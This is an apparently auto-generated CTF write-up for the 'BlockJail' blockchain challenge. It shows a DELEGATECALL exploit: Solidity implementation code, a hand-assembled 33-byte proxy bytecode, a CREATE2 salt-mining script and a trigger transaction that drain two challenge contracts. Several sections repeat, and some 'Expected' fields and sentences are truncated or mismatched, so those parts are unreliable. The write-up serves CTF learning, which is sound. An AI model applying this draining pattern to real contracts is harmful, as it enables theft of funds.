# BlockJail

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-976C5EEDE179E0EA`
> Repository: hax1ng/compfest-ctf-2026
> Original path: blockchain/blockjail/README.md
> Source: https://github.com/hax1ng/compfest-ctf-2026/blob/aa0743c843bd72a77c79b2bfd77c1d32521d75bb/blockchain/blockjail/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Lets infiltrate the palace again! Two contracts, a ruthless size and opcode restriction on what can register as an agent, and a hidden PalaceVault whose source was intentionally withheld. First blood.

## Concept

Reproduce the documented solution for BlockJail and recover the flag.

## Objective

Reproduce the documented solution for BlockJail and recover the flag.

## Prerequisites

- Install: npm install ethers@6 solc@0.8.30

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Initial Analysis
- Initial Analysis (command 2)
- The Vulnerability / Core Concept
- The Vulnerability / Core Concept (command 2)

## Phases

### analysis: Initial Analysis

The challenge ships two visible source files: Setup.sol and BlockJail.sol. PalaceVault.sol is intentionally absent — its bytecode lives on-chain but the source is not given. Setup.sol — the win condition: Three conditions must all be true simultaneously: 1. BlockJail.pathOpened() is true. 2. BlockJail's ETH balance is zero. 3. The hidden PalaceVault reports it is solved. The constructor splits the deployment ETH evenly: half to BlockJail, half to PalaceVault. We need to drain both. BlockJail.sol

Documented artifact:
function isSolved() external view returns (bool) {
    return TARGET.pathOpened()
        && address(TARGET).balance == 0
        && PalaceVault(PALACE).isSolved();
}

**Expected:** RETURNDATASIZE, RETURNDATACOPY, POP, GAS, PUSH0, RETURN, DELEGATECALL, REVERT, and the DUP/SWAP family.

### analysis: Initial Analysis (command 2)

The challenge ships two visible source files: Setup.sol and BlockJail.sol. PalaceVault.sol is intentionally absent — its bytecode lives on-chain but the source is not given. Setup.sol — the win condition: Three conditions must all be true simultaneously: 1. BlockJail.pathOpened() is true. 2. BlockJail's ETH balance is zero. 3. The hidden PalaceVault reports it is solved. The constructor splits the deployment ETH evenly: half to BlockJail, half to PalaceVault. We need to drain both. BlockJail.sol

Documented artifact:
function enter() external {
    if (agent != address(0) || msg.sender.code.length == 0) revert InvalidAgent();
    _validateAgentRuntime(msg.sender);
    agent = msg.sender;
    beneficiary = tx.origin;
}

**Expected:** RETURNDATASIZE, RETURNDATACOPY, POP, GAS, PUSH0, RETURN, DELEGATECALL, REVERT, and the DUP/SWAP family.

### analysis: The Vulnerability / Core Concept

The challenge is built around one fundamental property of DELEGATECALL: DELEGATECALL runs another contract's code but preserves the caller's address and storage context. From BlockJail's perspective, msg.sender is always the tiny agent — regardless of what the implementation contract does. The restriction (_validateAgentRuntime) is only ever applied to the tiny proxy contract that registers as the agent. The implementation contract it delegates to is never validated. That implementation can cont

Documented artifact:
wallet  →  tiny 33-byte agent  →  DELEGATECALL  →  AgentImplementation
                                                          │
                                                          ├─ TARGET.enter()    (msg.sender = agent ✓)
                                                          ├─ TARGET.openPath() (msg.sender = agent ✓)
                                                          ├─ TARGET.stealHeart()
                                                          └─ TARGET.infiltrate(card)

**Expected:** keccak256(0xff || deployer || salt || keccak256(init_code))
...
0x00001F207F2b85c0c71B2effca8eB5aA06B6d592

### analysis: The Vulnerability / Core Concept (command 2)

The challenge is built around one fundamental property of DELEGATECALL: DELEGATECALL runs another contract's code but preserves the caller's address and storage context. From BlockJail's perspective, msg.sender is always the tiny agent — regardless of what the implementation contract does. The restriction (_validateAgentRuntime) is only ever applied to the tiny proxy contract that registers as the agent. The implementation contract it delegates to is never validated. That implementation can cont

Documented artifact:
card[0]=0x00  card[1]=0x01  card[2]=0x03  card[3]=0x00  card[4]=0x01

Route 2:  storage[0] = 1        (sets the heart/success flag)
           → card[2] = 3
Route 3:  clear mapping[TARGET]
           → card[3] = 0
Route 0:  drain Palace ETH to tx.origin
           → card[4] = 1
Route 1:  → route 4 (success exit)

**Expected:** keccak256(0xff || deployer || salt || keccak256(init_code))
...
0x00001F207F2b85c0c71B2effca8eB5aA06B6d592

### exploitation: Step 1 — Write `AgentImplementation` (`Exploit.sol`)

The implementation has no size restriction. It calls all four agent-gated functions in sequence. A fallback is used instead of a named function because the tiny proxy sends empty calldata — nothing to route. Full source: Exploit.sol.

Documented artifact:
contract AgentImplementation {
    IBlockJail private immutable TARGET;

    constructor(address target) {
        TARGET = IBlockJail(target);
    }

    fallback() external payable {
        TARGET.enter();
        TARGET.openPath();
        TARGET.stealHeart();
        // Palace route path: 2 -> 3 -> 0 -> 1 -> 4
        TARGET.infiltrate(hex"0001030001");
    }
}

### analysis: Step 2 — Mine the vanity CREATE2 address

solve.js compiles AgentImplementation with the live TARGET address baked in as an immutable, hashes the init code, then increments a salt until the resulting CREATE2 address starts with 0x0000: The deterministic CREATE2 factory at 0x4e59b44847b379578588920cA78FbF26c0B4956C is pre-deployed on the challenge chain. We send it salt || initcode in a single transaction to deploy the implementation at the mined address.

```js
for (let i = 0n; ; i++) {
    salt = ethers.zeroPadValue(ethers.toBeHex(i), 32);
    impl = ethers.getCreate2Address(CREATE2_FACTORY, salt, initHash);
    if (impl.toLowerCase().startsWith('0x0000')) {
        console.log(`mined salt=${i} implementation=${impl}`);
        break;
    }
}
```

### analysis: Step 3 — Build the 33-byte agent runtime by hand

A standard minimal proxy is ~45 bytes — too large. We strip it down. Since the implementation uses a fallback and needs no calldata, we skip all calldata forwarding logic: With the mined address stripped of its leading 0x0000: Total: 33 bytes — under the 36-byte cap. Exactly one DELEGATECALL. The PUSH18 operand is ≤ type(uint144).max and points to deployed code. All opcodes are on the whitelist. The validator passes. The creation code that deploys exactly this 33-byte runtime: 0x21 is 33 in hex.

Documented artifact:
5f 5f 5f 5f        PUSH0 x4   — zeros for retOffset, retSize, argsOffset, argsSize
71       PUSH18     — the vanity implementation address (144 bits, fits the validator)
5a                 GAS        — gas forwarded
f4                 DELEGATECALL
50                 POP        — discard success flag
3d 5f 5f 3e        RETURNDATASIZE PUSH0 PUSH0 RETURNDATACOPY
3d 5f f3           RETURNDATASIZE PUSH0 RETURN

**Expected:** returns them.

### analysis: Step 3 — Build the 33-byte agent runtime by hand (command 2)

A standard minimal proxy is ~45 bytes — too large. We strip it down. Since the implementation uses a fallback and needs no calldata, we skip all calldata forwarding logic: With the mined address stripped of its leading 0x0000: Total: 33 bytes — under the 36-byte cap. Exactly one DELEGATECALL. The PUSH18 operand is ≤ type(uint144).max and points to deployed code. All opcodes are on the whitelist. The validator passes. The creation code that deploys exactly this 33-byte runtime: 0x21 is 33 in hex.

Documented artifact:
runtime = '5f5f5f5f71' + impl.slice(6) + '5af4503d5f5f3e3d5ff3'

**Expected:** returns them.

### analysis: Step 3 — Build the 33-byte agent runtime by hand (command 3)

A standard minimal proxy is ~45 bytes — too large. We strip it down. Since the implementation uses a fallback and needs no calldata, we skip all calldata forwarding logic: With the mined address stripped of its leading 0x0000: Total: 33 bytes — under the 36-byte cap. Exactly one DELEGATECALL. The PUSH18 operand is ≤ type(uint144).max and points to deployed code. All opcodes are on the whitelist. The validator passes. The creation code that deploys exactly this 33-byte runtime: 0x21 is 33 in hex.

```js
const creation = '0x6021600c60003960216000f3' + runtime.slice(2);
```

**Expected:** returns them.

### exploitation: Step 4 — Trigger the exploit

With the agent deployed, a single call with empty calldata kicks off the entire chain: The tiny proxy DELEGATECALLs the implementation. The implementation, running as the agent, calls: 1. TARGET.enter() — registers the tiny agent; sets beneficiary = tx.origin (our wallet). 2. TARGET.openPath() — sets pathOpened = true. 3. TARGET.stealHeart() — sends all of BlockJail's ETH to beneficiary. 4. TARGET.infiltrate(hex"0001030001") — relays the winning card to PalaceVault, which executes the 2→3→0→1→4

```js
const attackTx = await wallet.sendTransaction({to: agent, data: '0x', gasLimit: 5000000});
```

### analysis: Key Commands / Payloads

Install dependencies and run the solver: Winning PalaceVault card: Mined agent runtime (33 bytes): Example with the actual mined address: Expected terminal output:

```bash
npm install ethers@6 solc@0.8.30
node solve.js
```

**Expected:** 0x0001030001
...
0x5f5f5f5f711f207f2b85c0c71b2effca8eb5aa06b6d5925af4503d5f5f3e3d5ff3

### analysis: Key Commands / Payloads (command 2)

Install dependencies and run the solver: Winning PalaceVault card: Mined agent runtime (33 bytes): Example with the actual mined address: Expected terminal output:

Documented artifact:
5f5f5f5f715af4503d5f5f3e3d5ff3

**Expected:** 0x0001030001
...
0x5f5f5f5f711f207f2b85c0c71b2effca8eb5aa06b6d5925af4503d5f5f3e3d5ff3

## Lessons Learned

- DELEGATECALL is an escape hatch from code restrictions. _validateAgentRuntime only ever sees the proxy. Whatever the proxy delegates to is completely unrestricted. If you can register a proxy as the privileged party, you bypass the validation entirely.
- Removing features shrinks bytecode dramatically. A standard minimal proxy is ~45 bytes because it forwards calldata. We needed no calldata forwarding, so we dropped it and hit 33 bytes — well under the 36-byte limit. When you're up against a size constraint, ask what the proxy actually needs to do,
- CREATE2 makes small vanity addresses practical. A 2-byte (16-bit) prefix requirement averages ~65k attempts. That's under a second on any modern CPU. The salt search is entirely offline — no on-chain transactions until you have the address you want. Vanity address requirements are a creative gating
- Missing source code is an inconvenience, not a blocker. PalaceVault was intentionally hidden, but eth_getCode gives you the runtime. Function selectors, storage slot access patterns, and control flow are enough to reconstruct the logic. This is a realistic skill — not every contract you interact wit
- tx.origin should never be used for authorization. Here it is only used as a payout destination (beneficiary = tx.origin), which is safe in context. But using tx.origin for access control is a classic Solidity footgun — any contract in a call chain can manipulate it. Know the difference.

## Source

- Repository: `hax1ng/compfest-ctf-2026`
- Path: `blockchain/blockjail/README.md`
- Commit: `aa0743c843bd72a77c79b2bfd77c1d32521d75bb`
- URL: https://github.com/hax1ng/compfest-ctf-2026/blob/aa0743c843bd72a77c79b2bfd77c1d32521d75bb/blockchain/blockjail/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
